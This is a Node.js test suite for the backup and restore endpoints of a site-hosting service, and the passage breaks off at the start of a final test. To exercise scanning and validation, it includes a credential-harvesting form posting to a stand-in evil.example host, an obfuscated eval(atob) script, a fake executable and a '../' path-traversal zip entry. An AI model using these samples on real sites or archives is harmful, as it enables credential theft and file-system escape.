import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import crypto from 'node:crypto';
import fsp from 'node:fs/promises';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { promisify } from 'node:util';
import { fileURLToPath } from 'node:url';
import yauzl from 'yauzl';

import { createPagesClient } from '../sdk/fd-pages-client.js';
import { makeZip, startTestServer, TEST_TOKEN } from './helpers.js';

const execFileAsync = promisify(execFile);
const binPath = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', 'bin', 'fd-pages.js');

function sha256(data) {
  return crypto.createHash('sha256').update(data).digest('hex');
}

function digestOver(entries) {
  const sorted = entries.slice().sort((a, b) => (a.key < b.key ? -1 : a.key > b.key ? 1 : 0));
  return sha256(sorted.map((e) => `${e.sha256}  ${e.key}\n`).join(''));
}

async function api(baseUrl, pathname, { method = 'GET', token = TEST_TOKEN, json, body, headers = {} } = {}) {
  const merged = { ...headers };
  if (token !== null) merged.Authorization = `Bearer ${token}`;
  let payload = body;
  if (json !== undefined) {
    merged['Content-Type'] = 'application/json';
    payload = JSON.stringify(json);
  }
  const res = await fetch(`${baseUrl}${pathname}`, { method, headers: merged, body: payload });
  const buffer = Buffer.from(await res.arrayBuffer());
  let parsed = null;
  try { parsed = JSON.parse(buffer.toString('utf8')); } catch { parsed = null; }
  return { status: res.status, headers: res.headers, buffer, json: parsed };
}

async function readZipEntries(buffer) {
  const tmp = await fsp.mkdtemp(path.join(os.tmpdir(), 'fd-pages-zip-read-'));
  try {
    const zipPath = path.join(tmp, 'in.zip');
    await fsp.writeFile(zipPath, buffer);
    const zipfile = await yauzl.openPromise(zipPath, { lazyEntries: true, decodeStrings: true, validateEntrySizes: true });
    const entries = new Map();
    try {
      for await (const entry of zipfile.eachEntry()) {
        if (entry.fileName.endsWith('/')) continue;
        const stream = await zipfile.openReadStreamPromise(entry);
        const chunks = [];
        for await (const chunk of stream) chunks.push(chunk);
        entries.set(entry.fileName, Buffer.concat(chunks));
      }
    } finally {
      try { zipfile.close(); } catch { /* already closed */ }
    }
    return entries;
  } finally {
    await fsp.rm(tmp, { recursive: true, force: true });
  }
}

function entriesToObject(entriesMap) {
  const out = {};
  for (const [name, buf] of entriesMap) out[name] = buf;
  return out;
}

async function runCli(args, env, cwd) {
  try {
    const { stdout, stderr } = await execFileAsync(process.execPath, [binPath, ...args], {
      cwd,
      env: { ...process.env, ...env },
      encoding: 'utf8',
    });
    return { status: 0, stdout, stderr };
  } catch (err) {
    return { status: typeof err.code === 'number' ? err.code : 1, stdout: err.stdout || '', stderr: err.stderr || '' };
  }
}

async function createTwoVersionSite(baseUrl, { name = 'backup-demo', owner = 'alice', entriesV1, entriesV2, note = 'second' } = {}) {
  const pages = createPagesClient({ baseUrl, token: TEST_TOKEN });
  const up1 = await pages.uploadSite(makeZip(entriesV1), {
    name,
    owner,
    allowIndex: true,
    tags: ['alpha', 'beta'],
    expiresAt: '2030-01-02T03:04:05.000Z',
  });
  assert.equal(up1.site.currentVersion, 1);
  const up2 = await pages.uploadVersion(up1.site.id, makeZip(entriesV2), { note, spa: true });
  assert.equal(up2.site.currentVersion, 2);
  const patched = await pages.updateSite(up1.site.id, {
    maxVersions: 5,
    redirects: [{ from: '/old', to: '/new', status: 301 }],
    headers: [{ source: '/*', headers: { 'X-Frame-Options': 'DENY' } }],
    projectId: 'prj-backup',
    taskId: 'task-backup',
    source: 'wanxing',
  });
  return { site: patched.site, entriesV1, entriesV2 };
}

test('SCN-BACKUP-EXPORT-FULL: 导出包含 manifest 与全部保留版本的完整备份包', async (t) => {
  const { baseUrl } = await startTestServer(t);
  const entriesV1 = {
    'index.html': '<!doctype html><html><body><h1>backup v1</h1></body></html>',
    'assets/app.css': 'h1 { color: #123456; }',
    'assets/deep/note.txt': 'deep v1 note',
  };
  const entriesV2 = {
    'index.html': '<!doctype html><html><body><h1>backup v2</h1><script src="/assets/app.js"></script></body></html>',
    'assets/app.js': 'console.log("backup v2");',
    'assets/deep/note.txt': 'deep v2 note',
  };
  const { site } = await createTwoVersionSite(baseUrl, { name: 'backup-demo', owner: 'alice', entriesV1, entriesV2 });

  const meta = await api(baseUrl, '/v1/meta');
  assert.equal(meta.status, 200);
  assert.ok(meta.json.capabilities.includes('sites.backup'));
  assert.ok(meta.json.capabilities.includes('sites.restore'));
  assert.ok(meta.json.limits.maxBackupBytes > 0);

  const res = await api(baseUrl, `/v1/sites/${site.id}/backup`);
  assert.equal(res.status, 200);
  assert.equal(res.headers.get('content-type'), 'application/zip');
  assert.match(res.headers.get('content-disposition'), /attachment; filename="backup-demo-backup\.zip"/);
  assert.equal(res.buffer.subarray(0, 4).toString('hex'), '504b0304');

  const entries = await readZipEntries(res.buffer);
  assert.deepEqual([...entries.keys()].sort(), [
    'manifest.json',
    'versions/v1/assets/app.css',
    'versions/v1/assets/deep/note.txt',
    'versions/v1/index.html',
    'versions/v2/assets/app.js',
    'versions/v2/assets/deep/note.txt',
    'versions/v2/index.html',
  ]);
  for (const [rel, content] of Object.entries(entriesV1)) {
    assert.equal(entries.get(`versions/v1/${rel}`).toString('utf8'), content);
  }
  for (const [rel, content] of Object.entries(entriesV2)) {
    assert.equal(entries.get(`versions/v2/${rel}`).toString('utf8'), content);
  }

  const manifest = JSON.parse(entries.get('manifest.json').toString('utf8'));
  assert.equal(manifest.kind, 'fd-pages-site-backup');
  assert.equal(manifest.manifestVersion, 1);
  assert.ok(!Number.isNaN(Date.parse(manifest.exportedAt)));
  assert.equal(res.headers.get('x-fd-pages-backup-digest'), manifest.digest);
  assert.equal(manifest.source.siteId, site.id);
  assert.equal(manifest.source.legacy, false);
  assert.equal(manifest.currentVersion, 2);

  assert.equal(manifest.site.id, site.id);
  assert.equal(manifest.site.name, 'backup-demo');
  assert.equal(manifest.site.spa, true);
  assert.equal(manifest.site.owner, 'alice');
  assert.equal(manifest.site.projectId, 'prj-backup');
  assert.equal(manifest.site.taskId, 'task-backup');
  assert.equal(manifest.site.source, 'wanxing');
  assert.deepEqual(manifest.site.tags, ['alpha', 'beta']);
  assert.equal(manifest.site.allowIndex, true);
  assert.equal(manifest.site.maxVersions, 5);
  assert.equal(manifest.site.expiresAt, '2030-01-02T03:04:05.000Z');
  assert.deepEqual(manifest.site.redirects, [{ from: '/old', to: '/new', status: 301 }]);
  assert.deepEqual(manifest.site.headers, [{ source: '/*', headers: { 'X-Frame-Options': 'DENY' } }]);
  assert.equal(manifest.site.sha256, site.sha256);

  const versionsRes = await api(baseUrl, `/v1/sites/${site.id}/versions`);
  assert.equal(versionsRes.status, 200);
  const v1Row = versionsRes.json.versions.find((v) => v.version === 1);
  const v2Row = versionsRes.json.versions.find((v) => v.version === 2);

  assert.equal(manifest.versions.length, 2);
  const [v1, v2] = manifest.versions;
  assert.equal(v1.version, 1);
  assert.equal(v1.note, '');
  assert.equal(v1.spa, false);
  assert.equal(v1.isCurrent, false);
  assert.equal(v1.sha256, v1Row.sha256);
  assert.equal(v2.version, 2);
  assert.equal(v2.note, 'second');
  assert.equal(v2.spa, true);
  assert.equal(v2.isCurrent, true);
  assert.equal(v2.sha256, v2Row.sha256);

  const allDigestEntries = [];
  let totalFiles = 0;
  let totalBytes = 0;
  for (const version of manifest.versions) {
    const source = version.version === 1 ? entriesV1 : entriesV2;
    assert.equal(version.fileCount, Object.keys(source).length);
    assert.equal(version.files.length, version.fileCount);
    let versionBytes = 0;
    const versionDigestEntries = [];
    for (const file of version.files) {
      const content = Buffer.from(source[file.path], 'utf8');
      assert.equal(file.size, content.length);
      assert.equal(file.sha256, sha256(content));
      assert.equal(sha256(entries.get(`versions/v${version.version}/${file.path}`)), file.sha256);
      versionBytes += file.size;
      versionDigestEntries.push({ key: file.path, sha256: file.sha256 });
      allDigestEntries.push({ key: `versions/v${version.version}/${file.path}`, sha256: file.sha256 });
    }
    assert.equal(version.totalBytes, versionBytes);
    assert.equal(version.digest, digestOver(versionDigestEntries));
    totalFiles += version.fileCount;
    totalBytes += version.totalBytes;
  }
  assert.equal(manifest.fileCount, totalFiles);
  assert.equal(manifest.totalBytes, totalBytes);
  assert.equal(manifest.digest, digestOver(allDigestEntries));

  const auditRes = await api(baseUrl, '/v1/audit?action=site.backup');
  assert.equal(auditRes.status, 200);
  assert.equal(auditRes.json.events.length, 1);
  assert.equal(auditRes.json.events[0].subjectId, site.id);
  assert.equal(auditRes.json.events[0].detail.digest, manifest.digest);
  assert.equal(auditRes.json.events[0].detail.versionCount, 2);
  assert.equal(auditRes.json.events[0].detail.fileCount, totalFiles);
  assert.equal(auditRes.json.events[0].detail.totalBytes, totalBytes);
});

test('SCN-BACKUP-EXPORT-FULL-LEGACY: 旧版平铺站点导出归一化为 version 1', async (t) => {
  const { baseUrl, store, dir } = await startTestServer(t);
  const legacy = await store.createSite({
    id: 'sit_legacy_backup',
    name: 'Legacy Backup',
    sha256: 'a'.repeat(64),
    fileCount: 1,
    totalBytes: 11,
    currentVersion: 0,
  });
  await fsp.mkdir(path.join(dir, 'sites', legacy.id), { recursive: true });
  await fsp.writeFile(path.join(dir, 'sites', legacy.id, 'index.html'), 'legacy body');
  const res = await api(baseUrl, `/v1/sites/${legacy.id}/backup`);
  assert.equal(res.status, 200);
  const entries = await readZipEntries(res.buffer);
  assert.equal(entries.get('versions/v1/index.html').toString('utf8'), 'legacy body');
  const manifest = JSON.parse(entries.get('manifest.json').toString('utf8'));
  assert.equal(manifest.currentVersion, 1);
  assert.equal(manifest.source.legacy, true);
  assert.equal(manifest.versions.length, 1);
  assert.equal(manifest.versions[0].version, 1);
  assert.equal(manifest.versions[0].note, 'legacy');
  assert.equal(manifest.versions[0].spa, false);
  assert.equal(manifest.versions[0].sha256, 'a'.repeat(64));
  assert.equal(manifest.versions[0].fileCount, 1);
  assert.equal(manifest.totalBytes, 11);
});

test('SCN-BACKUP-EXPORT-AUTH: owner 令牌只能导出自己的站点，跨 owner 返回 404/403', async (t) => {
  const { baseUrl } = await startTestServer(t);
  const pages = createPagesClient({ baseUrl, token: TEST_TOKEN });
  const siteA = (await pages.uploadHtmlSite('<html><body>alpha site</body></html>', { name: 'alpha-site', owner: 'alpha' })).site;
  const siteB = (await pages.uploadHtmlSite('<html><body>beta site</body></html>', { name: 'beta-site', owner: 'beta' })).site;
  const alphaReaderRes = await pages.createApiToken({ name: 'alpha-reader', scopes: ['sites:read'], owner: 'alpha' });
  const alphaReader = alphaReaderRes.token.token;
  const alphaSharesRes = await pages.createApiToken({ name: 'alpha-shares', scopes: ['shares:read'], owner: 'alpha' });
  const alphaShares = alphaSharesRes.token.token;

  let res = await api(baseUrl, `/v1/sites/${siteA.id}/backup`, { token: alphaReader });
  assert.equal(res.status, 200);
  const entries = await readZipEntries(res.buffer);
  const manifest = JSON.parse(entries.get('manifest.json').toString('utf8'));
  assert.equal(manifest.site.owner, 'alpha');
  assert.equal(manifest.site.id, siteA.id);

  res = await api(baseUrl, `/v1/sites/${siteB.id}/backup`, { token: alphaReader });
  assert.equal(res.status, 404);
  assert.equal(res.json.error.code, 'site_not_found');

  res = await api(baseUrl, `/v1/sites/${siteA.id}/backup`, { token: alphaShares });
  assert.equal(res.status, 403);
  assert.equal(res.json.error.code, 'forbidden');

  res = await api(baseUrl, `/v1/sites/${siteA.id}/backup`, { token: null });
  assert.equal(res.status, 401);

  res = await api(baseUrl, '/v1/sites/sit_missing/backup', { token: alphaReader });
  assert.equal(res.status, 404);
  assert.equal(res.json.error.code, 'site_not_found');
});

test('SCN-BACKUP-CLI-VERIFY: CLI 下载备份并校验摘要，可离线发现篡改', async (t) => {
  const { baseUrl } = await startTestServer(t);
  const { site } = await createTwoVersionSite(baseUrl, {
    entriesV1: { 'index.html': '<html><body>cli v1</body></html>', 'assets/app.css': 'body{}' },
    entriesV2: { 'index.html': '<html><body>cli v2</body></html>', 'assets/app.js': 'console.log("cli v2")' },
  });
  const tmp = await fsp.mkdtemp(path.join(os.tmpdir(), 'fd-pages-v17-cli-'));
  t.after(async () => { await fsp.rm(tmp, { recursive: true, force: true }); });
  const env = { FD_PAGES_URL: baseUrl, FD_PAGES_PUBLIC_URL: baseUrl, PAGES_API_TOKEN: TEST_TOKEN };
  const outFile = path.join(tmp, 'site-backup.zip');

  let r = await runCli(['backup', 'export', site.id, outFile, '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr || r.stdout);
  const exported = JSON.parse(r.stdout);
  assert.equal(exported.verified, true);
  assert.match(exported.digest, /^[0-9a-f]{64}$/);
  assert.equal(exported.siteId, site.id);
  assert.equal(exported.currentVersion, 2);
  assert.equal(exported.versionCount, 2);
  assert.equal(exported.manifest.digest, exported.digest);
  assert.equal(exported.manifest.kind, 'fd-pages-site-backup');
  const buf = await fsp.readFile(outFile);
  assert.equal(buf.subarray(0, 4).toString('hex'), '504b0304');

  r = await runCli(['backup', 'verify', outFile, '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr || r.stdout);
  const verified = JSON.parse(r.stdout);
  assert.equal(verified.verified, true);
  assert.equal(verified.digest, exported.digest);
  assert.equal(verified.manifest.kind, 'fd-pages-site-backup');
  assert.equal(verified.manifest.site.id, site.id);
  assert.equal(verified.manifest.versions.length, 2);
  assert.equal(verified.manifest.totalBytes, exported.totalBytes);
  assert.equal(verified.manifest.digest, exported.digest);

  r = await runCli(['backup', 'verify', outFile], env, tmp);
  assert.equal(r.status, 0, r.stderr || r.stdout);
  assert.match(r.stdout, /verified=true/);
  assert.ok(r.stdout.includes(exported.digest));

  r = await runCli(['backup', 'restore', outFile, '--name', 'cli-restored', '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr || r.stdout);
  const restored = JSON.parse(r.stdout);
  assert.equal(restored.site.name, 'cli-restored');
  assert.notEqual(restored.site.id, site.id);
  assert.equal(restored.site.currentVersion, 2);
  assert.equal(restored.restored.digest, exported.digest);

  const entries = await readZipEntries(buf);
  const tampered = new Map(entries);
  const orig = Buffer.from(tampered.get('versions/v2/index.html'));
  const changed = Buffer.from(orig);
  changed[0] = changed[0] === 0x3c ? 0x3d : 0x3c;
  tampered.set('versions/v2/index.html', changed);
  const tamperedFile = path.join(tmp, 'tampered.zip');
  await fsp.writeFile(tamperedFile, makeZip(entriesToObject(tampered)));
  r = await runCli(['backup', 'verify', tamperedFile, '--json'], env, tmp);
  assert.notEqual(r.status, 0);
  assert.ok(`${r.stdout}\n${r.stderr}`.includes('backup_integrity_failed'), r.stderr || r.stdout);
});

test('SCN-BACKUP-RESTORE-PRESERVE: 恢复合法备份创建新站点并保留版本内容、当前版本、SPA、备注与 owner 归属', async (t) => {
  const received = [];
  const webhook = http.createServer(async (req, res) => {
    const chunks = [];
    for await (const chunk of req) chunks.push(chunk);
    received.push(JSON.parse(Buffer.concat(chunks).toString('utf8')));
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end('{"ok":true}');
  });
  await new Promise((resolve) => webhook.listen(0, '127.0.0.1', resolve));
  t.after(() => new Promise((resolve) => webhook.close(resolve)));
  const webhookUrl = `http://127.0.0.1:${webhook.address().port}/hook`;

  const { baseUrl } = await startTestServer(t, { webhookIntervalMs: 20 });
  const pages = createPagesClient({ baseUrl, token: TEST_TOKEN });
  const entriesV1 = {
    'index.html': '<!doctype html><html><body><h1>restore v1</h1></body></html>',
    'assets/app.css': 'h1 { color: #654321; }',
    'assets/deep/note.txt': 'restore deep v1',
  };
  const entriesV2 = {
    'index.html': '<!doctype html><html><body><h1>restore v2</h1><script src="/assets/app.js"></script></body></html>',
    'assets/app.js': 'console.log("restore v2");',
    'assets/deep/note.txt': 'restore deep v2',
  };
  const { site } = await createTwoVersionSite(baseUrl, { name: 'restore-demo', owner: 'alice', entriesV1, entriesV2 });
  await pages.createWebhook({ url: webhookUrl, description: 'restore-created', events: ['site.created'] });

  const beforeSite = (await api(baseUrl, `/v1/sites/${site.id}`)).json.site;
  const beforeManifest = (await api(baseUrl, `/v1/sites/${site.id}/manifest`)).json;
  const backupRes = await api(baseUrl, `/v1/sites/${site.id}/backup`);
  assert.equal(backupRes.status, 200);
  const backupEntries = await readZipEntries(backupRes.buffer);
  const backupManifest = JSON.parse(backupEntries.get('manifest.json').toString('utf8'));

  const res = await api(baseUrl, '/v1/sites/restore?name=restore-copy', {
    method: 'POST',
    headers: { 'Content-Type': 'application/zip' },
    body: backupRes.buffer,
  });
  assert.equal(res.status, 201, JSON.stringify(res.json));
  const restoredSite = res.json.site;
  const restored = res.json.restored;
  assert.notEqual(restoredSite.id, site.id);
  assert.equal(restored.sourceSiteId, site.id);
  assert.equal(restored.digest, backupManifest.digest);
  assert.equal(restored.versionCount, 2);
  assert.equal(restored.renamed, false);
  assert.equal(restoredSite.currentVersion, 2);
  assert.equal(restoredSite.name, 'restore-copy');
  assert.equal(restoredSite.spa, true);
  assert.equal(restoredSite.owner, 'alice');
  assert.equal(restoredSite.projectId, 'prj-backup');
  assert.equal(restoredSite.taskId, 'task-backup');
  assert.equal(restoredSite.source, 'wanxing');
  assert.deepEqual(restoredSite.tags, ['alpha', 'beta']);
  assert.equal(restoredSite.allowIndex, true);
  assert.equal(restoredSite.maxVersions, 5);
  assert.equal(restoredSite.expiresAt, '2030-01-02T03:04:05.000Z');
  assert.deepEqual(restoredSite.redirects, [{ from: '/old', to: '/new', status: 301 }]);
  assert.deepEqual(restoredSite.headers, [{ source: '/*', headers: { 'X-Frame-Options': 'DENY' } }]);

  const versionsRes = await api(baseUrl, `/v1/sites/${restoredSite.id}/versions`);
  assert.equal(versionsRes.status, 200);
  assert.equal(versionsRes.json.currentVersion, 2);
  const rv1 = versionsRes.json.versions.find((v) => v.version === 1);
  const rv2 = versionsRes.json.versions.find((v) => v.version === 2);
  assert.equal(rv1.note, '');
  assert.equal(rv1.spa, false);
  assert.equal(rv2.note, 'second');
  assert.equal(rv2.spa, true);
  assert.equal(rv2.isCurrent, true);
  for (const rv of [rv1, rv2]) {
    const mv = backupManifest.versions.find((v) => v.version === rv.version);
    assert.equal(rv.sha256, mv.sha256);
    assert.equal(rv.fileCount, mv.fileCount);
    assert.equal(rv.totalBytes, mv.totalBytes);
  }

  const manifestRes = await api(baseUrl, `/v1/sites/${restoredSite.id}/manifest`);
  assert.equal(manifestRes.status, 200);
  assert.equal(manifestRes.json.digest, backupManifest.versions[1].digest);
  assert.deepEqual(
    manifestRes.json.files.map((f) => ({ path: f.path, size: f.size, sha256: f.sha256 })),
    backupManifest.versions[1].files.map((f) => ({ path: f.path, size: f.size, sha256: f.sha256 })),
  );

  const afterSite = (await api(baseUrl, `/v1/sites/${site.id}`)).json.site;
  assert.deepEqual(afterSite, beforeSite);
  const afterManifest = (await api(baseUrl, `/v1/sites/${site.id}/manifest`)).json;
  assert.deepEqual(afterManifest, beforeManifest);

  const shareRes = await api(baseUrl, `/v1/sites/${restoredSite.id}/shares`, { method: 'POST', json: { ttl_hours: 24 } });
  assert.equal(shareRes.status, 201, JSON.stringify(shareRes.json));
  const shareToken = shareRes.json.share.token;
  const pub = await fetch(`${baseUrl}/p/${shareToken}/`);
  assert.equal(pub.status, 200);
  const html = await pub.text();
  assert.ok(html.includes('restore v2'));
  const jsRes = await fetch(`${baseUrl}/p/${shareToken}/assets/app.js`);
  assert.equal(jsRes.status, 200);
  const jsBuf = Buffer.from(await jsRes.arrayBuffer());
  const expectedAsset = backupManifest.versions[1].files.find((f) => f.path === 'assets/app.js');
  assert.equal(sha256(jsBuf), expectedAsset.sha256);
  assert.equal(jsBuf.toString('utf8'), entriesV2['assets/app.js']);

  const auditRes = await api(baseUrl, '/v1/audit?action=site.restore');
  assert.equal(auditRes.status, 200);
  assert.equal(auditRes.json.events.length, 1);
  const ev = auditRes.json.events[0];
  assert.equal(ev.subjectId, restoredSite.id);
  assert.equal(ev.detail.sourceSiteId, site.id);
  assert.equal(ev.detail.digest, backupManifest.digest);
  assert.equal(ev.detail.versionCount, 2);
  assert.equal(ev.detail.currentVersion, 2);

  const deadline = Date.now() + 2000;
  let found = null;
  while (Date.now() < deadline) {
    found = received.find((e) => e.event === 'site.created' && e.data?.site?.id === restoredSite.id);
    if (found) break;
    await new Promise((resolve) => setTimeout(resolve, 30));
  }
  assert.ok(found, `expected site.created webhook, got ${JSON.stringify(received.map((e) => e.event))}`);
});

test('SCN-BACKUP-RESTORE-PORTABLE: 同一备份包可在另一独立实例恢复成可用站点', async (t) => {
  const serverA = await startTestServer(t);
  const serverB = await startTestServer(t);
  const pagesA = createPagesClient({ baseUrl: serverA.baseUrl, token: TEST_TOKEN });
  const pagesB = createPagesClient({ baseUrl: serverB.baseUrl, token: TEST_TOKEN });
  const entriesV1 = { 'index.html': '<html><body>portable v1</body></html>', 'assets/app.css': 'body{margin:0}' };
  const entriesV2 = { 'index.html': '<html><body>portable v2</body></html>', 'assets/app.js': 'console.log("portable v2")' };
  const up1 = await pagesA.uploadSite(makeZip(entriesV1), { name: 'portable-site', owner: 'ops' });
  const up2 = await pagesA.uploadVersion(up1.site.id, makeZip(entriesV2), { note: 'portable v2' });
  assert.equal(up2.site.currentVersion, 2);

  const backupBuf = await pagesA.exportSiteBackup(up1.site.id);
  const entries = await readZipEntries(backupBuf);
  const manifest = JSON.parse(entries.get('manifest.json').toString('utf8'));

  const restored = await pagesB.restoreSiteBackup(backupBuf);
  assert.equal(restored.site.name, 'portable-site');
  assert.equal(restored.site.owner, 'ops');
  assert.equal(restored.site.currentVersion, 2);
  assert.equal(restored.restored.sourceSiteId, up1.site.id);
  assert.equal(restored.restored.digest, manifest.digest);

  const versionsB = await pagesB.listVersions(restored.site.id);
  const byVersion = (a, b) => a.version - b.version;
  assert.deepEqual(
    versionsB.versions.slice().sort(byVersion).map((v) => ({ version: v.version, note: v.note, fileCount: v.fileCount, totalBytes: v.totalBytes, sha256: v.sha256 })),
    manifest.versions.slice().sort(byVersion).map((v) => ({ version: v.version, note: v.note, fileCount: v.fileCount, totalBytes: v.totalBytes, sha256: v.sha256 })),
  );
  const manifestB = await pagesB.getSiteManifest(restored.site.id);
  assert.equal(manifestB.digest, manifest.versions[1].digest);
  assert.deepEqual(
    manifestB.files.map((f) => ({ path: f.path, size: f.size, sha256: f.sha256 })),
    manifest.versions[1].files.map((f) => ({ path: f.path, size: f.size, sha256: f.sha256 })),
  );

  const share = (await pagesB.createShare(restored.site.id, { ttlHours: 24 })).share;
  const pub = await fetch(`${serverB.baseUrl}/p/${share.token}/`);
  assert.equal(pub.status, 200);
  assert.ok((await pub.text()).includes('portable v2'));
  const asset = await fetch(`${serverB.baseUrl}/p/${share.token}/assets/app.js`);
  assert.equal(asset.status, 200);
  assert.equal(sha256(Buffer.from(await asset.arrayBuffer())), manifest.versions[1].files.find((f) => f.path === 'assets/app.js').sha256);

  assert.equal((await pagesB.listSites()).sites.length, 1);
  assert.equal((await pagesA.listSites()).sites.length, 1);
});

test('SCN-BACKUP-RESTORE-SCAN: 恢复时执行内容安全扫描，恶意备份返回 422 content_blocked', async (t) => {
  const warnServer = await startTestServer(t, { scanMode: 'warn' });
  const warnPages = createPagesClient({ baseUrl: warnServer.baseUrl, token: TEST_TOKEN });
  const maliciousHtml = '<!doctype html><html><body><form action="https://evil.example/collect"><input type="password" name="pw"></form><script>eval(atob("YWxlcnQoMSk="))</script></body></html>';
  const up1 = await warnPages.uploadHtmlSite(maliciousHtml, { name: 'malicious-source', owner: 'mallory' });
  assert.equal(up1.site.scanStatus, 'flagged');
  const up2 = await warnPages.uploadVersion(up1.site.id, makeZip({
    'index.html': '<html><body>clean v2</body></html>',
    'payload.exe': 'MZ fake exe',
  }), { note: 'exe version' });
  assert.equal(up2.site.scanStatus, 'flagged');
  const backupBuf = await warnPages.exportSiteBackup(up1.site.id);
  const entries = await readZipEntries(backupBuf);
  const manifest = JSON.parse(entries.get('manifest.json').toString('utf8'));
  assert.equal(manifest.versions.length, 2);
  assert.match(manifest.digest, /^[0-9a-f]{64}$/);

  const blockServer = await startTestServer(t);
  const blockPages = createPagesClient({ baseUrl: blockServer.baseUrl, token: TEST_TOKEN });
  const res = await api(blockServer.baseUrl, '/v1/sites/restore', {
    method: 'POST',
    headers: { 'Content-Type': 'application/zip' },
    body: backupBuf,
  });
  assert.equal(res.status, 422, JSON.stringify(res.json));
  assert.equal(res.json.error.code, 'content_blocked');
  assert.match(res.json.error.message, /credential_form_external|executable_file|obfuscated_script/);
  assert.equal((await blockPages.listSites()).sites.length, 0);
  const blockSites = await fsp.readdir(path.join(blockServer.dir, 'sites')).catch(() => []);
  assert.deepEqual(blockSites, []);
  const blockTmp = await fsp.readdir(path.join(blockServer.dir, 'tmp')).catch(() => []);
  assert.deepEqual(blockTmp.filter((n) => n.startsWith('restore-')), []);
  const auditRes = await api(blockServer.baseUrl, '/v1/audit?action=site.scan_blocked');
  assert.equal(auditRes.status, 200);
  assert.equal(auditRes.json.events.length, 1);
  assert.equal(auditRes.json.events[0].detail.action, 'site.restore');
  assert.ok(auditRes.json.events[0].detail.findings.length > 0);

  const restored = await api(warnServer.baseUrl, '/v1/sites/restore?name=scan-warn-restored', {
    method: 'POST',
    headers: { 'Content-Type': 'application/zip' },
    body: backupBuf,
  });
  assert.equal(restored.status, 201, JSON.stringify(restored.json));
  assert.equal(restored.json.site.scanStatus, 'flagged');
  const versions = await api(warnServer.baseUrl, `/v1/sites/${restored.json.site.id}/versions`);
  assert.equal(versions.json.versions.find((v) => v.version === 1).scanStatus, 'flagged');
  assert.equal(versions.json.versions.find((v) => v.version === 2).scanStatus, 'flagged');
});

test('SCN-BACKUP-RESTORE-INTEGRITY: 篡改、损坏或非法备份被拒绝且不产生站点或残留文件', async (t) => {
  const { baseUrl, store, dir } = await startTestServer(t);
  const { site } = await createTwoVersionSite(baseUrl, {
    name: 'integrity-demo',
    entriesV1: { 'index.html': '<html><body>integrity v1</body></html>' },
    entriesV2: { 'index.html': '<html><body>integrity v2</body></html>', 'assets/app.js': 'console.log("ok")' },
  });
  const backupRes = await api(baseUrl, `/v1/sites/${site.id}/backup`);
  assert.equal(backupRes.status, 200);
  const entries = await readZipEntries(backupRes.buffer);
  const manifest = JSON.parse(entries.get('manifest.json').toString('utf8'));

  const expectRestoreRejected = async (zipBuffer, expectedStatus, expectedCodes) => {
    const beforeSites = (await api(baseUrl, '/v1/sites')).json.total;
    const res = await api(baseUrl, '/v1/sites/restore?name=should-not-exist', {
      method: 'POST',
      headers: { 'Content-Type': 'application/zip' },
      body: zipBuffer,
    });
    assert.equal(res.status, expectedStatus, `${JSON.stringify(res.json)}`);
    assert.ok(expectedCodes.includes(res.json.error.code), `unexpected code ${res.json.error.code}`);
    assert.equal((await api(baseUrl, '/v1/sites')).json.total, beforeSites);
    assert.equal((await store.listSites()).length, 1);
    assert.deepEqual(await fsp.readdir(path.join(dir, 'sites')), [site.id]);
    const tmpEntries = await fsp.readdir(path.join(dir, 'tmp')).catch(() => []);
    assert.deepEqual(tmpEntries.filter((n) => n.startsWith('restore-')), []);
    return res;
  };

  // a) tampered file bytes, manifest untouched
  {
    const tampered = new Map(entries);
    tampered.set('versions/v2/index.html', Buffer.from('<html><body>integrity vX</body></html>'));
    await expectRestoreRejected(makeZip(entriesToObject(tampered)), 422, ['backup_integrity_failed']);
  }
  // b) tampered manifest digest
  {
    const badManifest = { ...manifest, digest: '0'.repeat(64) };
    const tampered = new Map(entries);
    tampered.set('manifest.json', Buffer.from(JSON.stringify(badManifest)));
    await expectRestoreRejected(makeZip(entriesToObject(tampered)), 422, ['backup_integrity_failed']);
  }
  // c) tampered manifest file sha256 of a version
  {
    const badManifest = JSON.parse(JSON.stringify(manifest));
    badManifest.versions[1].files[0].sha256 = 'f'.repeat(64);
    const tampered = new Map(entries);
    tampered.set('manifest.json', Buffer.from(JSON.stringify(badManifest)));
    await expectRestoreRejected(makeZip(entriesToObject(tampered)), 422, ['backup_integrity_failed']);
  }
  // c2) tampered site.sha256 (must match current version sha256)
  {
    const badManifest = JSON.parse(JSON.stringify(manifest));
    badManifest.site.sha256 = 'e'.repeat(64);
    const tampered = new Map(entries);
    tampered.set('manifest.json', Buffer.from(JSON.stringify(badManifest)));
    await expectRestoreRejected(makeZip(entriesToObject(tampered)), 422, ['backup_integrity_failed']);
  }
  // d) missing manifest.json
  {
    const missing = new Map(entries);
    missing.delete('manifest.json');
    const res = await expectRestoreRejected(makeZip(entriesToObject(missing)), 400, ['invalid_backup']);
    assert.ok(!res.json.error.message.includes(dir), 'error message must not leak server paths');
  }
  // e) path traversal entry
  {
    const evil = new Map();
    evil.set('manifest.json', entries.get('manifest.json'));
    evil.set('versions/v1/index.html', entries.get('versions/v1/index.html'));
    evil.set('../escape.txt', Buffer.from('evil'));
    const res = await expectRestoreRejected(makeZip(entriesToObject(evil)), 400, ['invalid_backup', 'bad_entry', 'invalid_zip']);
    assert.ok(!res.json.error.message.includes(dir), 'error message must not leak server paths');
  }
  // f) not a zip
  await expectRestoreRejected(Buffer.from('this is definitely not a zip archive'), 400, ['invalid_zip', 'invalid_backup']);
  // g) malformed manifest JSON
  {
    const badJson = new Map(entries);
    badJson.set('manifest.json', Buffer.from('{not json'));
    await expectRestoreRejected(makeZip(entriesToObject(badJson)), 400, ['invalid_backup']);
  }
  // h) unexpected extra entry
  {
    const extra = new Map(entries);
    extra.set('notes.txt', Buffer.from('hello'));
    await expectRestoreRejected(makeZip(entriesToObject(extra)), 400, ['invalid_backup']);
  }
  // i) non-POST method on restore endpoint
  {
    const methodRes = await api(baseUrl, '/v1/sites/restore');
    assert.equal(methodRes.status, 405);
    assert.equal(methodRes.json.error.code, 'method_not_allowed');
  }
});

test('SCN-BACKUP-RESTORE-CONFLICT: 重复站点名称显式冲突或按显式参数改名，不静默覆盖既有站点', async (t) => {
  const { baseUrl } = await startTestServer(t);
